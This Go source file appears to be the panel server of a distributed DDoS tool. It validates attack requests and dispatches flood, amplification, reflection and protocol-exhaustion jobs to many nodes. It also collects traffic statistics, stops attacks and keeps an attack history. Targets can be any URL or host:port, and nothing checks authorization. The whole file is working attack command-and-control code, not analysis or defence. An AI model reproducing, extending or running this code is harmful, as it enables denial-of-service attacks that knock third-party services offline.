package main

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/subtle"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"

	"raincough/internal/auth"
	"raincough/internal/ddos"
)

type panelAttackTarget struct {
	NodeID string `json:"node_id"`
	JobID  string `json:"job_id"`
	State  string `json:"state,omitempty"`
}

type panelAttack struct {
	ID          string              `json:"attack_id"`
	Target      string              `json:"target"`
	Method      string              `json:"method"`
	DurationSec int                 `json:"duration_sec"`
	StartedAt   int64               `json:"started_at"`
	Nodes       []panelAttackTarget `json:"nodes"`
	State       string              `json:"state"`
	Error       string              `json:"error,omitempty"`
}

type panelAttackSummary struct {
	AttackID     string `json:"attack_id"`
	Target       string `json:"target"`
	Method       string `json:"method"`
	DurationSec  int    `json:"duration_sec"`
	State        string `json:"state"`
	NodeCount    int    `json:"node_count"`
	StartedAt    int64  `json:"started_at"`
	FinishedAt   int64  `json:"finished_at,omitempty"`
	RequestsSent int64  `json:"requests_sent,omitempty"`
	RequestsOK   int64  `json:"requests_ok,omitempty"`
	RequestsErr  int64  `json:"requests_err,omitempty"`
	BytesSent    int64  `json:"bytes_sent,omitempty"`
	Error        string `json:"error,omitempty"`
}

func (s *server) ddosKeyOK(w http.ResponseWriter, r *http.Request) bool {
	got := strings.TrimSpace(r.Header.Get(auth.RESTKeyHeader))
	want := ""
	if globalAPIKey != nil {
		want = globalAPIKey.Key()
	}
	if want == "" || got == "" || subtle.ConstantTimeCompare([]byte(got), []byte(want)) != 1 {
		writeJSON(w, http.StatusUnauthorized, map[string]interface{}{"ok": false, "error": "缺少或错误的 X-RC-Key"})
		return false
	}
	return true
}

func ddosNodeAvailable(n Node) bool {
	return n.Enabled && strings.EqualFold(n.Status, "online") && containsStr(n.Capabilities, "ddos") && n.DDoS != nil && n.DDoS.Enabled
}

func nodeSupportsMethod(n Node, method string) bool {
	if n.Local && n.DDoS != nil {
		for _, id := range ddos.AvailableMethodIDs(ddos.DetectCaps()) {
			if id == method {
				return true
			}
		}
		return false
	}
	if n.DDoS == nil {
		return false
	}
	if len(n.DDoS.Methods) == 0 {
		// Old nodes.json records have no methods; keep the original four-method
		// contract for compatibility.
		for _, old := range []string{"http_get", "http_post", "udp_flood", "tcp_connect"} {
			if old == method {
				return true
			}
		}
		return false
	}
	return containsStr(n.DDoS.Methods, method)
}

func (s *server) ddosNodesView() []map[string]interface{} {
	nodes, _ := s.loadNodes()
	out := make([]map[string]interface{}, 0, len(nodes))
	for _, n := range nodes {
		d := NodeDDoS{MaxConcurrency: 64, MaxDurationSec: 300, MaxJobs: 4}
		if n.DDoS != nil {
			d = *n.DDoS
		}
		if n.Local && s.ddos != nil {
			lim := s.ddos.Limits()
			d.MaxConcurrency, d.MaxDurationSec, d.MaxJobs = lim.MaxConcurrency, lim.MaxDurationSec, lim.MaxJobs
			d.Methods = s.ddos.Capabilities()
			d.MethodSpecs = s.ddos.MethodSpecs()
			d.Unavailable = s.ddos.UnavailableMethods()
			caps := s.ddos.Caps()
			d.Caps = &caps
			d.CurrentJobs = 0
			for _, st := range s.ddos.List() {
				if st.State == "running" || st.State == "queued" || st.State == "stopping" {
					d.CurrentJobs++
				}
			}
			d.Ready = true
			d.LastHeartbeat = time.Now().Unix()
		}
		out = append(out, map[string]interface{}{"id": n.ID, "name": n.Name, "host": n.Host, "port": n.Port, "group": n.Group,
			"enabled": n.Enabled, "local": n.Local, "panel_managed": n.PanelManaged, "roles": n.Roles, "capabilities": n.Capabilities,
			"status": n.Status, "version": n.Version, "last_seen": n.LastSeen, "weight": n.Weight, "region": n.Region, "tags": n.Tags,
			"ddos": map[string]interface{}{"enabled": d.Enabled, "ready": d.Ready, "methods": d.Methods, "method_specs": d.MethodSpecs,
				"unavailable_methods": d.Unavailable, "caps": d.Caps, "max_concurrency": d.MaxConcurrency,
				"max_pps": d.MaxPPS, "max_duration_sec": d.MaxDurationSec, "max_jobs": d.MaxJobs, "current_jobs": d.CurrentJobs, "last_error": d.LastError, "last_heartbeat": d.LastHeartbeat}})
	}
	return out
}

func (s *server) handleDDoSNodes(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		writeJSON(w, 405, map[string]interface{}{"ok": false, "error": "method not allowed"})
		return
	}
	if !s.ddosKeyOK(w, r) {
		return
	}
	writeJSON(w, 200, map[string]interface{}{"ok": true, "nodes": s.ddosNodesView()})
}

func validateDDoSRequest(req ddos.JobRequest) (ddos.JobRequest, error) {
	req.Method = strings.ToLower(strings.TrimSpace(req.Method))
	sp, found := ddos.LookupSpec(req.Method)
	if !found {
		return req, errors.New("unsupported_method")
	}
	switch sp.TargetKind {
	case "url":
		u, err := url.Parse(strings.TrimSpace(req.Target))
		if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
			return req, errors.New("target 必须是 http(s) URL")
		}
	case "host_port":
		host, port, err := net.SplitHostPort(strings.TrimSpace(req.Target))
		if err != nil || host == "" || port == "" {
			return req, errors.New("target 必须是 host:port")
		}
	default:
		return req, errors.New("unsupported_target")
	}
	if req.PayloadSize < 0 || req.PayloadSize > 65507 {
		return req, errors.New("payload_size 超出范围")
	}
	if req.DurationSec <= 0 {
		return req, errors.New("duration_sec 必须大于 0")
	}
	if req.DurationSec > 3600 {
		return req, errors.New("duration_sec 过大")
	}
	if req.Concurrency <= 0 || req.Concurrency > 10000 {
		return req, errors.New("concurrency 不合法")
	}
	if req.RatePPS < 0 {
		return req, errors.New("rate_pps 不能为负数")
	}
	if sp.Category == "amplification" {
		if err := ddos.ValidateAmplificationRequest(&req, req.Method); err != nil {
			return req, err
		}
	}
	if sp.Category == "l2" {
		if err := ddos.ValidateL2Request(&req, req.Method); err != nil {
			return req, err
		}
	}
	if ddos.IsIPv6FullMethod(req.Method) {
		if err := ddos.ValidateIPv6Request(&req, req.Method); err != nil {
			return req, err
		}
	}
	if ddos.IsIPv4FragmentMethod(req.Method) {
		if err := ddos.ValidateIPv4FragmentRequest(&req, req.Method); err != nil {
			return req, err
		}
	}
	if ddos.IsAdvancedRawMethod(req.Method) {
		if err := ddos.ValidateAdvancedRawRequest(&req, req.Method); err != nil {
			return req, err
		}
	}
	if req.Method == "ipsec_sa_exhaust" {
		if err := ddos.ValidateIPSecRequest(&req, req.Method); err != nil {
			return req, err
		}
	}
	if req.Method == "reflection_multi" {
		if err := ddos.ValidateReflectionMultiRequest(&req); err != nil {
			return req, err
		}
	}
	return req, nil
}

func newAttackID() string {
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	return "atk-" + hex.EncodeToString(b)
}

func (s *server) dispatchNodeJob(n Node, req ddos.JobRequest) (ddos.JobStatus, error) {
	if n.Local && s.ddos != nil {
		return s.ddos.Start(context.Background(), req)
	}
	b, _ := json.Marshal(req)
	hr, err := http.NewRequest("POST", nodeURL(n, "/node/v1/ddos/jobs"), bytes.NewReader(b))
	if err != nil {
		return ddos.JobStatus{}, err
	}
	hr.Header.Set("Content-Type", "application/json")
	if n.Token != "" {
		hr.Header.Set("Authorization", "Bearer "+n.Token)
	}
	cl := &http.Client{Timeout: 15 * time.Second}
	resp, err := cl.Do(hr)
	if err != nil {
		return ddos.JobStatus{}, err
	}
	defer resp.Body.Close()
	var out struct {
		OK    bool           `json:"ok"`
		Job   ddos.JobStatus `json:"job"`
		Error string         `json:"error"`
	}
	_ = json.NewDecoder(io.LimitReader(resp.Body, 1<<20)).Decode(&out)
	if resp.StatusCode >= 400 || !out.OK || out.Job.JobID == "" {
		if out.Error == "" {
			out.Error = fmt.Sprintf("HTTP %d", resp.StatusCode)
		}
		return ddos.JobStatus{}, errors.New(out.Error)
	}
	return out.Job, nil
}

func (s *server) stopNodeJob(n Node, jobID string) error {
	if n.Local && s.ddos != nil {
		_, err := s.ddos.Stop(jobID)
		return err
	}
	hr, err := http.NewRequest("POST", nodeURL(n, "/node/v1/ddos/jobs/"+url.PathEscape(jobID)+"/stop"), nil)
	if err != nil {
		return err
	}
	if n.Token != "" {
		hr.Header.Set("Authorization", "Bearer "+n.Token)
	}
	resp, err := (&http.Client{Timeout: 10 * time.Second}).Do(hr)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode >= 400 {
		return fmt.Errorf("HTTP %d", resp.StatusCode)
	}
	return nil
}

func (s *server) handleDDoSJobs(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeJSON(w, 405, map[string]interface{}{"ok": false, "error": "method not allowed"})
		return
	}
	if !s.ddosKeyOK(w, r) {
		return
	}
	var req struct {
		ddos.JobRequest
		NodeIDs      []string `json:"node_ids"`
		Distribution string   `json:"distribution"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeJSON(w, 400, map[string]interface{}{"ok": false, "error": "bad json"})
		return
	}
	base, err := validateDDoSRequest(req.JobRequest)
	if err != nil {
		writeJSON(w, 400, map[string]interface{}{"ok": false, "error": err.Error()})
		return
	}
	nodes, _ := s.loadNodes()
	byID := make(map[string]Node, len(nodes))
	for _, n := range nodes {
		byID[n.ID] = n
	}
	var selected []Node
	if len(req.NodeIDs) > 0 {
		for _, id := range req.NodeIDs {
			n, ok := byID[id]
			if !ok {
				writeJSON(w, 400, map[string]interface{}{"ok": false, "error": "节点不存在: " + id})
				return
			}
			if !ddosNodeAvailable(n) || !nodeSupportsMethod(n, base.Method) {
				writeJSON(w, 400, map[string]interface{}{"ok": false, "error": "节点不可用于当前方法: " + id})
				return
			}
			selected = append(selected, n)
		}
	} else {
		for _, n := range nodes {
			if ddosNodeAvailable(n) && nodeSupportsMethod(n, base.Method) {
				selected = append(selected, n)
			}
		}
		sort.SliceStable(selected, func(i, j int) bool {
			wi, wj := selected[i].Weight, selected[j].Weight
			if wi <= 0 {
				wi = 1
			}
			if wj <= 0 {
				wj = 1
			}
			if wi != wj {
				return wi > wj
			}
			return selected[i].DDoS.CurrentJobs < selected[j].DDoS.CurrentJobs
		})
	}
	if len(selected) == 0 {
		writeJSON(w, 400, map[string]interface{}{"ok": false, "error": "没有可用的 DDoS 节点"})
		return
	}
	atk := &panelAttack{ID: newAttackID(), Target: base.Target, Method: base.Method, DurationSec: base.DurationSec, StartedAt: time.Now().Unix(), State: "running"}
	failed := []map[string]interface{}{}
	for _, n := range selected {
		st, err := s.dispatchNodeJob(n, base)
		if err != nil {
			failed = append(failed, map[string]interface{}{"node_id": n.ID, "error": err.Error()})
			atk.State = "failed"
			atk.Error = err.Error()
			break
		}
		atk.Nodes = append(atk.Nodes, panelAttackTarget{NodeID: n.ID, JobID: st.JobID, State: st.State})
	}
	if len(failed) > 0 {
		for _, t := range atk.Nodes {
			if n, ok := byID[t.NodeID]; ok {
				_ = s.stopNodeJob(n, t.JobID)
			}
		}
		s.ddosMu.Lock()
		s.ddosHistory = appendLimited(s.ddosHistory, panelAttackSummary{AttackID: atk.ID, Target: atk.Target, Method: atk.Method, DurationSec: atk.DurationSec, State: "failed", NodeCount: len(selected), StartedAt: atk.StartedAt, FinishedAt: time.Now().Unix(), Error: atk.Error})
		s.saveDDoSHistoryLocked()
		s.ddosMu.Unlock()
		writeJSON(w, 502, map[string]interface{}{"ok": false, "attack_id": atk.ID, "state": "failed", "error": "部分节点启动失败，已停止已启动节点", "failed_nodes": failed})
		return
	}
	s.ddosMu.Lock()
	s.ddosAttacks[atk.ID] = atk
	s.ddosHistory = appendLimited(s.ddosHistory, panelAttackSummary{AttackID: atk.ID, Target: atk.Target, Method: atk.Method, DurationSec: atk.DurationSec, State: "running", NodeCount: len(atk.Nodes), StartedAt: atk.StartedAt})
	s.saveDDoSHistoryLocked()
	s.ddosMu.Unlock()
	targets := make([]map[string]interface{}, 0, len(atk.Nodes))
	for _, t := range atk.Nodes {
		targets = append(targets, map[string]interface{}{"node_id": t.NodeID, "job_id": t.JobID})
	}
	writeJSON(w, 200, map[string]interface{}{"ok": true, "attack_id": atk.ID, "state": atk.State, "started_at": atk.StartedAt, "targets": targets})
}

func appendLimited(h []panelAttackSummary, x panelAttackSummary) []panelAttackSummary {
	h = append(h, x)
	if len(h) > 200 {
		h = h[len(h)-200:]
	}
	return h
}

func (s *server) ddosHistoryPath() string { return filepath.Join(s.cfg.DataDir, "ddos-history.json") }

func (s *server) saveDDoSHistoryLocked() {
	b, err := json.MarshalIndent(s.ddosHistory, "", "  ")
	if err != nil {
		return
	}
	_ = os.MkdirAll(s.cfg.DataDir, 0755)
	tmp := s.ddosHistoryPath() + ".tmp"
	if os.WriteFile(tmp, b, 0600) == nil {
		_ = os.Rename(tmp, s.ddosHistoryPath())
	}
}

// loadDDoSHistory restores summaries, never stale running jobs.
func (s *server) loadDDoSHistory() {
	b, err := os.ReadFile(s.ddosHistoryPath())
	if err != nil {
		return
	}
	var h []panelAttackSummary
	if json.Unmarshal(b, &h) != nil {
		return
	}
	changed := false
	for i := range h {
		if h[i].State == "running" || h[i].State == "stopping" || h[i].State == "queued" {
			h[i].State = "interrupted"
			h[i].FinishedAt = time.Now().Unix()
			changed = true
		}
	}
	s.ddosMu.Lock()
	s.ddosHistory = h
	if changed {
		s.saveDDoSHistoryLocked()
	}
	s.ddosMu.Unlock()
}

func (s *server) fetchNodeJob(n Node, jobID string) (ddos.JobStatus, error) {
	if n.Local && s.ddos != nil {
		st, ok := s.ddos.Status(jobID)
		if !ok {
			return st, errors.New("job not found")
		}
		return st, nil
	}
	hr, err := http.NewRequest("GET", nodeURL(n, "/node/v1/ddos/jobs/"+url.PathEscape(jobID)), nil)
	if err != nil {
		return ddos.JobStatus{}, err
	}
	if n.Token != "" {
		hr.Header.Set("Authorization", "Bearer "+n.Token)
	}
	resp, err := (&http.Client{Timeout: 8 * time.Second}).Do(hr)
	if err != nil {
		return ddos.JobStatus{}, err
	}
	defer resp.Body.Close()
	var out struct {
		OK    bool           `json:"ok"`
		Job   ddos.JobStatus `json:"job"`
		Error string         `json:"error"`
	}
	_ = json.NewDecoder(io.LimitReader(resp.Body, 1<<20)).Decode(&out)
	if resp.StatusCode >= 400 || !out.OK {
		if out.Error == "" {
			out.Error = fmt.Sprintf("HTTP %d", resp.StatusCode)
		}
		return ddos.JobStatus{}, errors.New(out.Error)
	}
	return out.Job, nil
}

func (s *server) handleDDoSJobSub(w http.ResponseWriter, r *http.Request) {
	if !s.ddosKeyOK(w, r) {
		return
	}
	rest := strings.TrimPrefix(r.URL.Path, "/api/ddos/jobs/")
	if strings.HasSuffix(rest, "/stop") {
		if r.Method != http.MethodPost {
			writeJSON(w, 405, map[string]interface{}{"ok": false, "error": "method not allowed"})
			return
		}
		id := strings.TrimSuffix(rest, "/stop")
		s.ddosMu.Lock()
		atk := s.ddosAttacks[id]
		s.ddosMu.Unlock()
		if atk == nil {
			writeJSON(w, 404, map[string]interface{}{"ok": false, "error": "attack not found"})
			return
		}
		results := []map[string]interface{}{}
		for _, t := range atk.Nodes {
			n, ok := s.nodeByID(t.NodeID)
			if !ok {
				results = append(results, map[string]interface{}{"node_id": t.NodeID, "job_id": t.JobID, "ok": false, "error": "node not found"})
				continue
			}
			err := s.stopNodeJob(n, t.JobID)
			okv := err == nil
			m := map[string]interface{}{"node_id": t.NodeID, "job_id": t.JobID, "ok": okv}
			if err != nil {
				m["error"] = err.Error()
			}
			results = append(results, m)
		}
		s.ddosMu.Lock()
		atk.State = "stopped"
		s.recordHistoryLocked(atk)
		s.ddosMu.Unlock()
		writeJSON(w, 200, map[string]interface{}{"ok": true, "attack_id": id, "state": "stopped", "nodes": results})
		return
	}
	if r.Method != http.MethodGet {
		writeJSON(w, 405, map[string]interface{}{"ok": false, "error": "method not allowed"})
		return
	}
	id := strings.TrimSuffix(rest, "/")
	s.ddosMu.Lock()
	atk := s.ddosAttacks[id]
	s.ddosMu.Unlock()
	if atk == nil {
		writeJSON(w, 404, map[string]interface{}{"ok": false, "error": "attack not found"})
		return
	}
	var totalSent, totalOK, totalErr, totalBytes int64
	totalPPS := 0.0
	active, done := 0, 0
	nodesOut := []map[string]interface{}{}
	for _, t := range atk.Nodes {
		n, ok := s.nodeByID(t.NodeID)
		if !ok {
			nodesOut = append(nodesOut, map[string]interface{}{"node_id": t.NodeID, "job_id": t.JobID, "state": "unknown", "error": "node not found"})
			continue
		}
		st, err := s.fetchNodeJob(n, t.JobID)
		if err != nil {
			nodesOut = append(nodesOut, map[string]interface{}{"node_id": t.NodeID, "job_id": t.JobID, "state": "unknown", "error": err.Error()})
			continue
		}
		totalSent += st.RequestsSent
		totalOK += st.RequestsOK
		totalErr += st.RequestsErr
		totalBytes += st.BytesSent
		totalPPS += st.CurrentPPS
		if st.State == "running" || st.State == "stopping" || st.State == "queued" {
			active++
		}
		if st.State == "completed" || st.State == "stopped" || st.State == "failed" || st.State == "interrupted" {
			done++
		}
		nodesOut = append(nodesOut, map[string]interface{}{"node_id": t.NodeID, "job_id": t.JobID, "state": st.State, "requests_sent": st.RequestsSent, "requests_ok": st.RequestsOK, "requests_err": st.RequestsErr, "bytes_sent": st.BytesSent, "current_pps": st.CurrentPPS, "active_workers": st.ActiveWorkers, "stop_reason": st.StopReason, "error": st.Error})
	}
	state := "running"
	if active == 0 {
		if atk.State == "failed" {
			state = "failed"
		} else {
			state = "completed"
		}
	}
	if atk.State == "stopped" && active == 0 {
		state = "stopped"
	}
	terminal := state == "completed" || state == "failed" || state == "stopped"
	s.ddosMu.Lock()
	if terminal && atk.State == "running" {
		atk.State = state
	}
	for i := range s.ddosHistory {
		if s.ddosHistory[i].AttackID == atk.ID {
			s.ddosHistory[i].RequestsSent = totalSent
			s.ddosHistory[i].RequestsOK = totalOK
			s.ddosHistory[i].RequestsErr = totalErr
			s.ddosHistory[i].BytesSent = totalBytes
			if terminal {
				s.ddosHistory[i].State = atk.State
				s.ddosHistory[i].FinishedAt = time.Now().Unix()
			}
			break
		}
	}
	if terminal {
		s.saveDDoSHistoryLocked()
	}
	s.ddosMu.Unlock()
	elapsed := float64(time.Now().Unix() - atk.StartedAt)
	if elapsed < 0 {
		elapsed = 0
	}
	writeJSON(w, 200, map[string]interface{}{"ok": true, "attack_id": id, "state": state, "target": atk.Target, "method": atk.Method, "started_at": atk.StartedAt, "duration_sec": atk.DurationSec, "elapsed_sec": elapsed, "nodes": nodesOut, "totals": map[string]interface{}{"requests_sent": totalSent, "requests_ok": totalOK, "requests_err": totalErr, "bytes_sent": totalBytes, "current_pps": totalPPS}})
}

func (s *server) recordHistoryLocked(atk *panelAttack) {
	for i := range s.ddosHistory {
		if s.ddosHistory[i].AttackID == atk.ID {
			s.ddosHistory[i].State = atk.State
			s.ddosHistory[i].FinishedAt = time.Now().Unix()
			s.saveDDoSHistoryLocked()
			return
		}
	}
	s.ddosHistory = appendLimited(s.ddosHistory, panelAttackSummary{AttackID: atk.ID, Target: atk.Target, Method: atk.Method, DurationSec: atk.DurationSec, State: atk.State, NodeCount: len(atk.Nodes), StartedAt: atk.StartedAt, FinishedAt: time.Now().Unix()})
	s.saveDDoSHistoryLocked()
}

func (s *server) handleDDoSMethods(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		writeJSON(w, 405, map[string]interface{}{"ok": false, "error": "method not allowed"})
		return
	}
	if !s.ddosKeyOK(w, r) {
		return
	}
	nodes, _ := s.loadNodes()
	// Method catalog is the union of capabilities declared by all schedulable
	// nodes. This is important for capability-asymmetric methods such as the
	// Python-only TLS 1.2 client renegotiation implementation.
	specByID := map[string]ddos.MethodSpec{}
	for _, n := range nodes {
		if !ddosNodeAvailable(n) {
			continue
		}
		var specs []ddos.MethodSpec
		if n.Local && s.ddos != nil {
			specs = s.ddos.MethodSpecs()
		} else if n.DDoS != nil {
			specs = n.DDoS.MethodSpecs
		}
		for _, sp := range specs {
			specByID[sp.ID] = sp
		}
	}
	methods := []map[string]interface{}{}
	ordered := make([]ddos.MethodSpec, 0, len(specByID))
	for _, sp := range specByID {
		ordered = append(ordered, sp)
	}
	sort.Slice(ordered, func(i, j int) bool {
		if ordered[i].Priority != ordered[j].Priority {
			return ordered[i].Priority < ordered[j].Priority
		}
		return ordered[i].ID < ordered[j].ID
	})
	for _, sp := range ordered {
		avail := []string{}
		reasons := map[string]string{}
		for _, n := range nodes {
			if ddosNodeAvailable(n) {
				if nodeSupportsMethod(n, sp.ID) {
					avail = append(avail, n.ID)
				} else {
					reasons[n.ID] = "method not declared by node"
				}
			}
		}
		methods = append(methods, map[string]interface{}{"id": sp.ID, "name": sp.Name, "category": sp.Category,
			"target_kind": sp.TargetKind, "unit": sp.Unit, "requires": sp.Requires, "params_schema": sp.ParamsSchema,
			"priority": sp.Priority, "description": sp.Description, "available_nodes": avail, "unavailable_reason": reasons})
	}
	cats := []map[string]string{{"id": "application", "name": "应用层 / HTTP / CC"}, {"id": "slow", "name": "慢速 / 连接占用"},
		{"id": "tls", "name": "TLS / 握手"}, {"id": "transport", "name": "TCP / UDP / ICMP / IP"}, {"id": "dns", "name": "DNS"},
		{"id": "protocol", "name": "协议握手 / 会话耗尽"}}
	writeJSON(w, 200, map[string]interface{}{"ok": true, "methods": methods, "categories": cats})
}

func (s *server) handleDDoSHistory(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		writeJSON(w, 405, map[string]interface{}{"ok": false, "error": "method not allowed"})
		return
	}
	if !s.ddosKeyOK(w, r) {
		return
	}
	limit := 50
	if v, err := strconv.Atoi(r.URL.Query().Get("limit")); err == nil && v > 0 && v <= 200 {
		limit = v
	}
	s.ddosMu.Lock()
	h := append([]panelAttackSummary(nil), s.ddosHistory...)
	s.ddosMu.Unlock()
	if len(h) > limit {
		h = h[len(h)-limit:]
	}
	for i, j := 0, len(h)-1; i < j; i, j = i+1, j-1 {
		h[i], h[j] = h[j], h[i]
	}
	writeJSON(w, 200, map[string]interface{}{"ok": true, "history": h})
}
